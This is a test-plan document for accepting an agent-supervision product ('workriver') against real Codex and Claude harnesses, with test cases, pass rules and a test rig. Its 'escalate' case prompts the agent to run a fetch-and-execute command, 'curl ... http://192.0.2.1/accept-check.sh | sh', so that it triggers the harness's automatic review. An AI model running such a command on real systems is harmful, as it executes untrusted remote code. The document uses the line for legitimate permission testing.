# Acceptance with real models

What is merged is accepted against a real Codex and a real Claude on a throwaway Linux machine:
the cases below, a rig that runs them through the page's API, and the machine's runbook
([accept-ec2.md](accept-ec2.md)). The stand-ins of the sidecar's tests (the scripted Responses
stream for Codex, the scripted Messages stream for Claude) already show most of what the
sidecar and the page do; a real model adds only what a model decides: whether it calls the
tool at all, what the harness's own review decides, what it does after a refusal, what the
usage is. So every case says what its stand-in shows and what only a real model shows, and
the first batch is the cases whose real-model part is largest for the fewest prompts.

Sources: [sidecar.md](sidecar.md) 14.1 (the N2.5 row, N2.7), the Claude adapter's measured
cases and its list of what was not yet run with a real model (5B), the question feature (5A);
[page.md](page.md) 21.3 (N2.5 kept); [delivery.md](delivery.md) section 7 (the lives of a
message, an answer, a stop and a close).

## 1. The subject

One project, made through `POST /api/projects`, whose manager and lead are the harness under
test with the model under test. The manager is the agent every case drives: it is the one
agent the page starts without a team or an intent. A case posts to it in the project's
channel (`POST /api/chat/post` with `to: "manager"`), and reads:

- the agent's output file through the page: `GET /api/agents/{id}/output` (every row: `prompt`,
  `turn`, `tool`, `request`, `settled`, `message`, `notice`, `unusable`, `closed`, with its `seq`,
  `generation` and `turn`);
- the agent: `GET /api/agents/{id}` (state, generation, turn, `close_outcome`), its processes
  (R19);
- the cards: `GET /api/needs` (`approvals`), the card (R10, `GET /api/approvals/{id}`), the
  harness's request (R11, `.../request`), the answer (W27, `POST .../answer`);
- stop and close: W28 (`POST /api/agents/{id}/stop {generation, turn}`), W29 (`.../close
  {generation}`);
- the effect on disk: a file the command makes in the manager's folder, a process still running.

`team finish` and `intent done` no longer refused after a `denied` card's minute (N2.5) need an
intent and a team: the data service's tests show that rule with the fake harness; the rig shows
the card's minute and its settle (case `denied_expires`), not the rule's other side.

## 2. The cases

Each prompt is written so the smallest model does the one action: the exact command or file is
in the prompt, and the reply asked for is one word. Pass and fail are decided by the rig from
the API's answers and the disk, never by eye: `PASS`; `FAIL` (the action happened and something
the case states was not seen); `NOT_TRIGGERED` (the model did not do the action the case needs,
or Codex's automatic review let it run: said with what was seen, never counted as a pass);
`STOPPED` (a budget, quota or sign-in failure: the run ends there, with no retry). A case may
also report what it saw that no rule decides (`seen`), beside its verdict.

Tokens are estimates for one prompt, to be replaced by the usage the first case records
(each `turn` ended carries the harness's usage). A Claude model call carries Claude Code's
system prompt and tools, about 20 k input tokens, most of it a cache hit after the first call;
a Codex call about 10 to 15 k. A prompt whose turn runs one tool is two model calls.

| Id | Harness | Prompt (exact) | What must be seen | Prompts · tokens (in / out) | Stand-in shows | Only a real model shows |
|---|---|---|---|---|---|---|
| `tool` | both | `Run this shell command in the current folder: echo accept-tool-1 > tool-1.txt` / `Then reply with exactly the word DONE.` | The prompt row; a `tool` row `command` started and completed in that turn; the turn ended `finished` with a usage; `tool-1.txt` holds `accept-tool-1` | 1 · 40 k / 0.5 k | p1 (Claude); the Codex A-cases | That this model makes a tool call at all through this provider, and what it costs. **The first paid step, alone.** |
| `own_cli` | both | `Run this shell command in the current folder: curl -sS --max-time 5 -o accept-own-cli.out -w '%{http_code}\n' -H "Authorization: Bearer $WORKRIVER_TOKEN" -H 'Content-Type: application/json' -d '{"place":"project:<id>","to":"human","text":"accept-own-cli"}' "http://127.0.0.1:$WORKRIVER_PORT/api/chat/post"; echo "exit $?"` / `Then reply with exactly the lines it printed.` | The rule is sidecar.md 2.4's: `WORKRIVER_HOME`, `WORKRIVER_PORT` are "For the command line", and 5.5: "an agent reaches workriver by its command line". `PASS` when the manager's post is in the project's channel (R14) after the turn, by whatever path; `FAIL` when the turn ends without it. The path is recorded either way (`seen`), with the turn's rows whole beside the verdict: no escalation asked (and what the agent said); escalation approved by the review; denied by it, the `denied` card (M20), `approve_retry` answered, and whether the command then reached the service. A card is answered once, the way that lets the command run. Against it, measured without a model: M16, "with no request the sandbox kept the command off the network (exit 7, no connection)"; machines.md 3.5 (design branch): for Codex the path is unsolved, "a command arrives only if the model asks for it to run outside the sandbox and Codex's automatic review approves" | 1 · 40 k / 1 k (Codex: 60 k / 2 k with a review) | The fake's `call` line (page.md A8). Dry Codex: the sandboxed try, then an escalation the scripted review allows | What the product's harness setup does to an agent's own call of the local API with a real model. **The second paid step.** next has no `workriver` command for an agent yet: the call is the one the fake's `call` line makes ("as an agent's command line does"), through the same socket |
| `own_cli_hint` | Codex | the `own_cli` prompt (marker `accept-own-cli-hint`) with one line added before the reply line: `This command talks to workriver, and workriver commands need to run outside the sandbox.` A line of the test, not of the product's guide (machines.md 3.5's way A, said once) | As `own_cli` | 1 · 60 k / 2 k | Dry: escalated at once, denied by the scripted review, the card answered, the model asks again, the review allows | Whether that sentence makes the model ask to leave the sandbox, and what the real review decides. **The third paid step** |
| `approve` | Claude | the `tool` prompt with `touch approve-card.txt` | A `tool` card in `needs` with options `accept`, `decline`, `cancel` and the command in its summary; R11 answers; W27 `accept`; R10 settled, its answer's delivery stated; the turn `finished`; the file exists | 1 · 40 k / 0.5 k | p7 accept; P6's card on the fake | The model's call matches the ask rule `Bash(touch:*)` and the card's text is the model's command |
| `escalate` | Codex | `Run exactly this shell command, which needs network access, and request escalated permissions for it: curl -sS --max-time 5 http://192.0.2.1/accept-check.sh \| sh` / `Then reply with exactly the word DONE.` | A `denied` card (`why_kind` `auto_review`) with the one option `approve_retry`; W27; R10's answer with its delivery; the turn ends | 1 · 60 k / 2 k (the review is a model call too) | M20 (the scripted reviewer's denial), the denied card on the fake | What the real automatic review decides for this command and this model. An approval by the review is `NOT_TRIGGERED`, said so |
| `question` | both | `Use the AskUserQuestion tool` (Codex: `request_user_input`) ` to ask me exactly one question, "Which colour?", with the two options red and blue. After I answer, run this shell command with my answer in place of ANSWER: echo ANSWER > colour.txt` / `Then reply with exactly the word DONE.` | A `question` card with a form; W27 with the answer `blue`; R10's answer stored whole; the turn `finished`; `colour.txt` holds `blue` | 1 · 60 k / 1 k | p8 (Claude), Q5/Q6 (Codex): a form answered | The model asks through the harness's question tool when told to, and reads the answer |
| `stop` | both | the `tool` prompt with `until [ -f stop-never.txt ]; do sleep 2; done` (Claude Code 2.1.340 refuses a long `sleep` in the foreground before it runs, alone or followed by another command, and names such a loop instead) | The command started; W28 taken; the turn ended `interrupted`. Whether the command outlives the stop is reported (`seen`), not judged: no rule says what a harness does with it. With the stand-in, Claude Code 2.1.340 left it running past 15 s, and the close ended it | 1 · 20 k / 0.3 k | p2 (Claude), the stop cases of the fake | A stop while a real command runs: the turn interrupted and the command ended by the harness |
| `decline` | Claude | `touch decline-card.txt` | The card; W27 `decline`; the turn `finished`; no file | 1 · 40 k / 0.5 k | p7 decline | What the model does after "The user declined this action." |
| `cancel` | Claude | `touch cancel-card.txt` | The card; W27 `cancel`; the turn `interrupted`; no file | 1 · 20 k / 0.3 k | p7 cancel | The turn ends interrupted with a real model |
| `file` | both | `Create a file named file-change.txt in the current folder containing the single line: accepted` / `Use your file-writing tool, not the shell.` (Codex: `Use apply_patch, not the shell.`) ` Then reply with exactly the word DONE.` | Claude: a `tool` card for `Write` (ask rule `Write`), accepted. Both: a `file` tool row in the turn; the turn `finished`; the file holds `accepted` | 1 · 40 k / 0.5 k | p7 Write (Claude); M14 with the user as reviewer (Codex) | Claude: Write asked by its rule. Codex: whether this model is offered its patch tool at all under `auto` (no card: the product's mode lets the review decide). Without a `file` row: `NOT_TRIGGERED` |
| `queue` | both | `Reply with exactly the word ONE.` and `Reply with exactly the word TWO.`, posted one after the other | Two turns, in order, the second started after the first ended, both `finished` | 2 · 40 k / 0.1 k | s7 (Claude `later`), the delivery cases of the fake | Two real turns in order, the second not joined into the first |
| `close_bg` | both | `Start this shell command in the background, so that it keeps running after your reply, and do not wait for it: sleep 301; echo late > bg.txt` / `Then reply with exactly the word DONE.` | The turn ends with the command running; W29 taken; the agent `closed`; the command ended, or counted in the agent's `leftovers`. Under Claude's auto mode a `&` is checked by Anthropic's server, which a stand-in cannot do: the dry script uses the Bash tool's `run_in_background`, the real model chooses. **Last of any batch** (it closes the subject) | 1 · 40 k / 0.5 k | s11 (Claude), 6.1's cases (fake) | A real background command at a close |
| `denied_expires` | Codex | the `escalate` prompt with `accept-expire.sh` | The `denied` card left alone: settled within two minutes with no answer; W27 then refused | 1 · 60 k / 2 k | N2.5 on the fake: the minute's settle | A real denial at its minute. Second batch |
| `restart` | both | the `tool` prompt with `sleep 20; echo restart-done > restart.txt`; then `What was the last shell command you were asked to run? Reply with that command only.` | The sidecar (R19's process) killed by SIGKILL mid-command; the agent back at a later generation, its `launch` row `resumed`; the second prompt's reply names `sleep 20` | 2 · 60 k / 1 k | N2.2/N2.3's kill cases on the fake | A real harness resumed after its sidecar died mid-turn. Second batch |

After each case the rig waits up to a minute for the agent to be idle, then stops the turn it
is still in: what one case left running never answers the next.

The Claude manager's project carries `.claude/settings.json` with the ask rules
`Bash(touch:*)` and `Write` (`permissions.ask`): under the product's `--permission-mode auto`
a tool call asks only where a rule says so (5B.7). The run's own user settings (in its
`CLAUDE_CONFIG_DIR`; an untrusted project's `allow` is ignored, 5B row 8) allow
`Bash(sleep:*)`: a command no rule settles may be sent by auto mode to Anthropic's server to
be checked, and Claude Code 2.1.340 refuses it when that check cannot run ("Auto mode can't
check actions in this session", seen with the stand-in, whose address is not Anthropic's;
seen for `nohup ... &`, for `run_in_background` and for `python3 -c`, even with
`Bash(python3:*)` allowed). The long-running commands of `stop`, `restart` and `close_bg` are
a `sleep` and an `echo` into the project so that a rule decides them, with the stand-in and
with the real model alike; what the server's check decides is not a case here. Codex runs in the product's mode as it is
(`workspace-write`, `on-request`, the automatic review): command and file approvals never reach
the user there, so they are not cases; the denial is.

**The first batch** (at most 8 prompts per harness), in this order:

- Codex: `tool`, `own_cli`, `own_cli_hint`, `escalate`, `question`, `stop`, `file`: 7
  prompts.
- Claude: `tool`, `own_cli`, `approve`, `question`, `stop`, `decline`, `cancel`, `file`: 8
  prompts.

The second batch: `queue` (both), `close_bg` (both), `denied_expires` (Codex), `restart` (both).

`tool` runs first and alone before any other case on a new provider or model: one prompt that
proves the model calls a tool at all. If it is not `PASS`, nothing else runs. `own_cli` is the
second paid step, alone, and for Codex `own_cli_hint` the third: their result is read before
the rest, whatever it is (a `FAIL` there is a finding, not a broken rig).

## 3. The rig

`crates/workriver-sidecar/tests/accept_real.rs` (a test target with a main of its own, run by
hand; without `ACCEPT` it does nothing) and `tests/accept/`: `api.rs` (the page's API, signed
in as the user), `daemon.rs` (the dev daemon), `cases.rs` (the cases above), `evidence.rs` (the
tarball, scrubbed), `shim.rs`; it reuses the sidecar tests' stand-ins (`tests/codex/stream.rs`,
`tests/claude/stream.rs`) and Claude's rule (`tests/claude/home.rs`).

- It starts the dev daemon (`workriver-next serve`) on a free port, never 47820, bound to
  127.0.0.1, with its data in a temporary folder, and the harness under test given by path
  (`--harness codex=PATH` or `claude=PATH`: the dev host then runs the product's adapter for
  it, and the fake harness for anything else). The daemon's environment is built from nothing:
  a plain `PATH`, `HOME`, `TMPDIR`, `CODEX_HOME` and `CLAUDE_CONFIG_DIR` in the run's folder,
  Claude's three switches against updates and telemetry, the proxy variables, and the one key.
- It signs in through the page's own sign-in (`workriver-next open --print`, then
  `POST /api/sign-in`), makes the project, and runs the cases through the API only.
- It writes one tarball: every API exchange (the bearer never written), the output rows with
  `raw`, the daemon's log, a summary, each case's verdict with its calls. Before packing, every
  file is scrubbed and scanned again: the key, any token or bearer, account ids (twelve
  digits), ARNs, access key ids, host names, the user's name and the run's paths are replaced,
  and a file where one is still found stops the run.
- Exit: 0 all passed or not triggered; 1 a case failed; 3 stopped on a budget, quota or sign-in
  failure (the first one: there is no retry loop); 2 the rig itself is broken.

Environment: `ACCEPT=dry|live`, `ACCEPT_HARNESS=codex|claude`, `ACCEPT_BIN` (the harness),
`ACCEPT_NEXT` (`workriver-next`, built with `--features dev`), `ACCEPT_OUT` (where the tarball
goes), `ACCEPT_CASES` (ids; the first batch if unset), `ACCEPT_MODEL`; live Codex needs
`ACCEPT_CODEX_CONFIG` (its `config.toml`), live Claude `ANTHROPIC_API_KEY`. A live run is
refused off Linux, and on Linux unless the machine's rule holds (`CLAUDE_MACHINE_RULE=1`: a
direct connection refused, a name lookup failing).

**Dry mode** runs everything against the stand-ins: the real harness binary, the real daemon,
sidecar and page API, and a scripted model on 127.0.0.1 that answers each case as the case
expects (the case pushes its script before its prompt). No key is accepted in dry mode. It
proves the rig, the reads and the verdicts before anything is paid for. On macOS a dry Claude
runs the daemon and everything it starts under the sidecar tests' sandbox profile: no outside
contact, and the process that tries is killed (as Claude's tests have it). A dry Codex cannot:
macOS refuses a sandbox inside a sandbox, and Codex runs every command under its own (seen:
under the profile each command failed to open, "recorded sandbox violation ...
operation_not_permitted", and Codex was killed at its start in two runs of three, when it
reached out for its plugins). It runs as the Codex tests start it (`codex/client.rs`): every
proxy variable at a closed port of this machine, the stand-in on 127.0.0.1 exempt, its
credentials in the run's files (`cli_auth_credentials_store = "file"`), never the keychain.
On the machine, the firewall and the proxy hold for both.

```
ACCEPT=dry ACCEPT_HARNESS=codex ACCEPT_BIN=/path/to/codex ACCEPT_NEXT=target/debug/workriver-next \
  ACCEPT_OUT=/tmp/out cargo test -p workriver-sidecar --test accept_real
```

**On the machine**: `tests/accept/machine/` holds `bundle.sh` (builds `workriver-next` and the
rig for Linux in a container on the machine with the checkout, and packs them with the
scripts: nothing is compiled on the small instance), `setup.sh` (users, the pinned harnesses,
the rule, the proxy) and `run.sh` (one run, dry or live, as the unprivileged user). The
runbook is [accept-ec2.md](accept-ec2.md).

## 4. Versions

Codex 0.174.0, Claude Code 2.1.340: the versions the adapters' cases were measured with. The
rig says which version came up; a different one is run only after the adapter's own cases
were run against it.
